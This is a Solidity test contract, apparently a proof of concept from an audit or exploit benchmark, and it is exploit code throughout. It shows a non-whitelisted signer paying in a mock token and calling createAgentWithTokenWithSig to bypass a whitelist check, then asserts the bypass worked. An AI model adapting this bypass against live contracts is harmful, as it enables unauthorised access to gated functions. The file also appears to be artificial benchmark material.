// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_201_L03_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndApprove(address signer) private {
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        assertFalse(blueprint.isWhitelistUser(signer), "signer unexpectedly whitelisted");

        _fundAndApprove(signer);

        bytes32 pid = keccak256(abi.encodePacked("whitelist-bypass-signed-payment"));
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pid, proposal, privateWorker, serverURL, address(mockToken), sig
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(signer), "signer became whitelisted");
        (,, bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 1, "agent not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "no deployment request");
    }
}
